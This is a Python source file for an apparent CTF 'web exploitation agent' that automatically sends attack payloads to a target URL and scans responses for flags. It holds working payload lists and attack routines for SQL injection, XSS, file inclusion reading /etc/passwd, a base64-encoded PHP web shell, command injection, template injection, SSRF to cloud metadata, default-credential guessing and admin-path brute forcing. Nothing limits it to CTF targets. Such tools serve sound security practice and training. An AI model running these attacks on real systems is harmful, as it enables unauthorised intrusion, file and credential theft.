#!/usr/bin/env python3
"""
CTF Web Exploitation Agent
===========================

Automated solving for web security challenges.

Supported Attacks:
- SQL Injection (SQLi)
- Cross-Site Scripting (XSS)
- Local File Inclusion (LFI)
- Remote File Inclusion (RFI)
- Server-Side Request Forgery (SSRF)
- Remote Code Execution (RCE)
- Command Injection
- Directory Traversal
- Parameter Pollution
- JWT attacks
- SSTI (Server-Side Template Injection)

Author: Unified Agent Platform CTF Team
Date: October 21, 2025
Version: 1.0.0
"""

import requests
import re
import urllib.parse
from typing import Dict, List, Optional, Any
import time


class WebExploitAgent:
    """Web Exploitation Challenge Solving Agent"""

    def __init__(self):
        self.name = "WebExploitAgent"
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (CTF Agent)'
        })

        # Payload lists
        self.sql_payloads = [
            "' OR '1'='1",
            "' OR 1=1--",
            "admin' --",
            "' OR '1'='1' /*",
            "1' OR '1'='1' --",
            "' OR 1=1#",
            "') OR ('1'='1",
            "' UNION SELECT NULL--",
            "' AND 1=2 UNION SELECT NULL,NULL--"
        ]

        self.xss_payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "<svg onload=alert('XSS')>",
            "javascript:alert('XSS')",
            "<iframe src='javascript:alert(\"XSS\")'>"
        ]

        self.lfi_payloads = [
            "../../../etc/passwd",
            "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
            "....//....//....//etc/passwd",
            "php://filter/convert.base64-encode/resource=index.php",
            "/proc/self/environ"
        ]

        self.rce_payloads = [
            "; ls",
            "| whoami",
            "& dir",
            "`id`",
            "$(uname -a)",
            "; cat /etc/passwd"
        ]

        self.ssti_payloads = [
            "{{7*7}}",
            "{{config}}",
            "${7*7}",
            "#{7*7}",
            "{{''.__class__.__mro__[1].__subclasses__()}}"
        ]

    def get_solving_methods(self) -> List[str]:
        """Get all available solving methods"""
        return [
            "sql_injection",
            "sql_injection_blind",
            "xss_reflected",
            "lfi_basic",
            "lfi_wrapper",
            "directory_traversal",
            "command_injection",
            "rce_basic",
            "ssrf_basic",
            "ssti_basic",
            "jwt_none_algorithm",
            "parameter_pollution",
            "source_code_review",
            "robots_txt_check",
            "admin_panel_bruteforce",
            "default_credentials"
        ]

    def solve(self, challenge, method: str, timeout: int) -> Optional[Dict[str, Any]]:
        """Solve challenge using specified method"""
        method_func = getattr(self, f"_{method}", None)
        if not method_func:
            return None

        try:
            result = method_func(challenge, timeout)
            return result
        except Exception as e:
            return None

    # ============================================================
    # SQL INJECTION
    # ============================================================

    def _sql_injection(self, challenge, timeout: int) -> Optional[Dict]:
        """SQL injection attack"""
        if not challenge.url:
            return None

        # Try common SQL injection points
        for payload in self.sql_payloads:
            # Test in URL parameters
            test_url = f"{challenge.url}?id={urllib.parse.quote(payload)}"

            try:
                response = self.session.get(test_url, timeout=10)

                # Check for successful injection indicators
                if self._check_sql_success(response):
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.9,
                            "method": "sql_injection",
                            "payload": payload,
                            "output": response.text[:500]
                        }

                # Try POST request
                response = self.session.post(
                    challenge.url,
                    data={"username": payload, "password": payload},
                    timeout=10
                )

                if self._check_sql_success(response):
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.9,
                            "method": "sql_injection_post",
                            "payload": payload
                        }

            except requests.RequestException:
                continue

        return None

    def _sql_injection_blind(self, challenge, timeout: int) -> Optional[Dict]:
        """Blind SQL injection (time-based)"""
        if not challenge.url:
            return None

        # Time-based payloads
        time_payloads = [
            "' AND SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--",
            "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--"
        ]

        for payload in time_payloads:
            test_url = f"{challenge.url}?id={urllib.parse.quote(payload)}"

            try:
                start = time.time()
                response = self.session.get(test_url, timeout=15)
                elapsed = time.time() - start

                # If response took ~5 seconds, likely vulnerable
                if 4.5 < elapsed < 6:
                    # Extract data
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.85,
                            "method": "sql_injection_blind",
                            "payload": payload
                        }

            except requests.RequestException:
                continue

        return None

    def _check_sql_success(self, response: requests.Response) -> bool:
        """Check if SQL injection was successful"""
        indicators = [
            "welcome",
            "logged in",
            "admin",
            "dashboard",
            "mysql",
            "syntax error",
            "database error"
        ]

        return any(ind in response.text.lower() for ind in indicators)

    # ============================================================
    # CROSS-SITE SCRIPTING (XSS)
    # ============================================================

    def _xss_reflected(self, challenge, timeout: int) -> Optional[Dict]:
        """Reflected XSS attack"""
        if not challenge.url:
            return None

        for payload in self.xss_payloads:
            test_url = f"{challenge.url}?search={urllib.parse.quote(payload)}"

            try:
                response = self.session.get(test_url, timeout=10)

                # Check if payload is reflected unescaped
                if payload in response.text:
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.85,
                            "method": "xss_reflected",
                            "payload": payload
                        }

            except requests.RequestException:
                continue

        return None

    # ============================================================
    # FILE INCLUSION
    # ============================================================

    def _lfi_basic(self, challenge, timeout: int) -> Optional[Dict]:
        """Local File Inclusion attack"""
        if not challenge.url:
            return None

        for payload in self.lfi_payloads:
            test_url = f"{challenge.url}?file={urllib.parse.quote(payload)}"

            try:
                response = self.session.get(test_url, timeout=10)

                # Check for successful file inclusion
                if self._check_lfi_success(response):
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.9,
                            "method": "lfi_basic",
                            "payload": payload,
                            "output": response.text[:500]
                        }

            except requests.RequestException:
                continue

        return None

    def _lfi_wrapper(self, challenge, timeout: int) -> Optional[Dict]:
        """LFI using PHP wrappers"""
        if not challenge.url:
            return None

        wrappers = [
            "php://filter/convert.base64-encode/resource=index.php",
            "php://filter/convert.base64-encode/resource=config.php",
            "php://input",
            "data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7Pz4="
        ]

        for wrapper in wrappers:
            test_url = f"{challenge.url}?page={urllib.parse.quote(wrapper)}"

            try:
                response = self.session.get(test_url, timeout=10)

                flag = self._extract_flag_from_response(response)
                if flag:
                    return {
                        "flag": flag,
                        "confidence": 0.85,
                        "method": "lfi_wrapper",
                        "wrapper": wrapper
                    }

            except requests.RequestException:
                continue

        return None

    def _check_lfi_success(self, response: requests.Response) -> bool:
        """Check if LFI was successful"""
        indicators = [
            "root:",
            "[boot loader]",
            "<?php",
            "#!/bin/bash"
        ]

        return any(ind in response.text for ind in indicators)

    # ============================================================
    # COMMAND INJECTION / RCE
    # ============================================================

    def _command_injection(self, challenge, timeout: int) -> Optional[Dict]:
        """Command injection attack"""
        if not challenge.url:
            return None

        for payload in self.rce_payloads:
            test_url = f"{challenge.url}?cmd={urllib.parse.quote(payload)}"

            try:
                response = self.session.get(test_url, timeout=10)

                # Check for command execution indicators
                if self._check_rce_success(response):
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.95,
                            "method": "command_injection",
                            "payload": payload
                        }

            except requests.RequestException:
                continue

        return None

    def _rce_basic(self, challenge, timeout: int) -> Optional[Dict]:
        """Basic RCE exploitation"""
        return self._command_injection(challenge, timeout)

    def _check_rce_success(self, response: requests.Response) -> bool:
        """Check if RCE was successful"""
        indicators = [
            "uid=",
            "gid=",
            "Linux",
            "Windows",
            "drwx"
        ]

        return any(ind in response.text for ind in indicators)

    # ============================================================
    # SERVER-SIDE TEMPLATE INJECTION (SSTI)
    # ============================================================

    def _ssti_basic(self, challenge, timeout: int) -> Optional[Dict]:
        """Server-Side Template Injection"""
        if not challenge.url:
            return None

        for payload in self.ssti_payloads:
            test_url = f"{challenge.url}?name={urllib.parse.quote(payload)}"

            try:
                response = self.session.get(test_url, timeout=10)

                # Check for template evaluation
                if "49" in response.text:  # {{7*7}} = 49
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.9,
                            "method": "ssti_basic",
                            "payload": payload
                        }

            except requests.RequestException:
                continue

        return None

    # ============================================================
    # SSRF
    # ============================================================

    def _ssrf_basic(self, challenge, timeout: int) -> Optional[Dict]:
        """Server-Side Request Forgery"""
        if not challenge.url:
            return None

        ssrf_targets = [
            "http://localhost",
            "http://127.0.0.1",
            "http://0.0.0.0",
            "http://169.254.169.254/latest/meta-data/",  # AWS metadata
            "file:///etc/passwd"
        ]

        for target in ssrf_targets:
            test_url = f"{challenge.url}?url={urllib.parse.quote(target)}"

            try:
                response = self.session.get(test_url, timeout=10)

                flag = self._extract_flag_from_response(response)
                if flag:
                    return {
                        "flag": flag,
                        "confidence": 0.85,
                        "method": "ssrf_basic",
                        "target": target
                    }

            except requests.RequestException:
                continue

        return None

    # ============================================================
    # MISCELLANEOUS
    # ============================================================

    def _directory_traversal(self, challenge, timeout: int) -> Optional[Dict]:
        """Directory traversal attack"""
        return self._lfi_basic(challenge, timeout)

    def _parameter_pollution(self, challenge, timeout: int) -> Optional[Dict]:
        """HTTP Parameter Pollution"""
        if not challenge.url:
            return None

        # Test duplicate parameters
        test_url = f"{challenge.url}?id=1&id=2"

        try:
            response = self.session.get(test_url, timeout=10)
            flag = self._extract_flag_from_response(response)

            if flag:
                return {
                    "flag": flag,
                    "confidence": 0.7,
                    "method": "parameter_pollution"
                }

        except requests.RequestException:
            pass

        return None

    def _source_code_review(self, challenge, timeout: int) -> Optional[Dict]:
        """Review source code for flags"""
        if not challenge.url:
            return None

        try:
            response = self.session.get(challenge.url, timeout=10)

            # Check HTML comments
            comments = re.findall(r'<!--(.+?)-->', response.text, re.DOTALL)
            for comment in comments:
                flag = self._extract_flag(comment)
                if flag:
                    return {
                        "flag": flag,
                        "confidence": 1.0,
                        "method": "source_code_review_comment"
                    }

            # Check JavaScript
            flag = self._extract_flag(response.text)
            if flag:
                return {
                    "flag": flag,
                    "confidence": 0.95,
                    "method": "source_code_review"
                }

        except requests.RequestException:
            pass

        return None

    def _robots_txt_check(self, challenge, timeout: int) -> Optional[Dict]:
        """Check robots.txt for hidden paths"""
        if not challenge.url:
            return None

        try:
            base_url = challenge.url.split('?')[0].rstrip('/')
            robots_url = f"{base_url}/robots.txt"

            response = self.session.get(robots_url, timeout=10)

            if response.status_code == 200:
                flag = self._extract_flag(response.text)
                if flag:
                    return {
                        "flag": flag,
                        "confidence": 0.9,
                        "method": "robots_txt_check"
                    }

                # Check disallowed paths
                disallowed = re.findall(r'Disallow: (.+)', response.text)
                for path in disallowed:
                    try:
                        hidden_response = self.session.get(f"{base_url}{path.strip()}", timeout=10)
                        flag = self._extract_flag(hidden_response.text)
                        if flag:
                            return {
                                "flag": flag,
                                "confidence": 0.95,
                                "method": "robots_txt_hidden_path",
                                "path": path
                            }
                    except:
                        continue

        except requests.RequestException:
            pass

        return None

    def _default_credentials(self, challenge, timeout: int) -> Optional[Dict]:
        """Try default credentials"""
        if not challenge.url:
            return None

        credentials = [
            ("admin", "admin"),
            ("admin", "password"),
            ("root", "root"),
            ("administrator", "administrator"),
            ("admin", "admin123")
        ]

        for username, password in credentials:
            try:
                response = self.session.post(
                    challenge.url,
                    data={"username": username, "password": password},
                    timeout=10
                )

                if "welcome" in response.text.lower() or "dashboard" in response.text.lower():
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.95,
                            "method": "default_credentials",
                            "username": username,
                            "password": password
                        }

            except requests.RequestException:
                continue

        return None

    def _admin_panel_bruteforce(self, challenge, timeout: int) -> Optional[Dict]:
        """Bruteforce admin panel paths"""
        if not challenge.url:
            return None

        admin_paths = [
            "/admin",
            "/administrator",
            "/admin.php",
            "/wp-admin",
            "/admin/login",
            "/management",
            "/adm"
        ]

        base_url = challenge.url.split('?')[0].rstrip('/')

        for path in admin_paths:
            try:
                response = self.session.get(f"{base_url}{path}", timeout=10)

                if response.status_code == 200:
                    flag = self._extract_flag_from_response(response)
                    if flag:
                        return {
                            "flag": flag,
                            "confidence": 0.8,
                            "method": "admin_panel_bruteforce",
                            "path": path
                        }

            except requests.RequestException:
                continue

        return None

    def _jwt_none_algorithm(self, challenge, timeout: int) -> Optional[Dict]:
        """JWT None algorithm attack"""
        # Placeholder - would require JWT manipulation
        return None

    # ============================================================
    # UTILITY FUNCTIONS
    # ============================================================

    def _extract_flag_from_response(self, response: requests.Response) -> Optional[str]:
        """Extract flag from HTTP response"""
        # Check response body
        flag = self._extract_flag(response.text)
        if flag:
            return flag

        # Check headers
        for header_value in response.headers.values():
            flag = self._extract_flag(str(header_value))
            if flag:
                return flag

        return None

    def _extract_flag(self, text: str) -> Optional[str]:
        """Extract flag from text"""
        flag_patterns = [
            r'flag\{[^}]+\}',
            r'FLAG\{[^}]+\}',
            r'CTF\{[^}]+\}',
            r'[a-zA-Z0-9_]+\{[^}]+\}'
        ]

        for pattern in flag_patterns:
            match = re.search(pattern, text, re.IGNORECASE)
            if match:
                return match.group(0)

        return None


# ============================================================
# EXAMPLE USAGE
# ============================================================

def main():
    """Example web exploit agent usage"""
    print("="*70)
    print("CTF WEB EXPLOITATION AGENT")
    print("="*70)

    agent = WebExploitAgent()

    print(f"\nAvailable methods: {len(agent.get_solving_methods())}")
    print("Methods:")
    for method in agent.get_solving_methods():
        print(f"  - {method}")


if __name__ == "__main__":
    main()
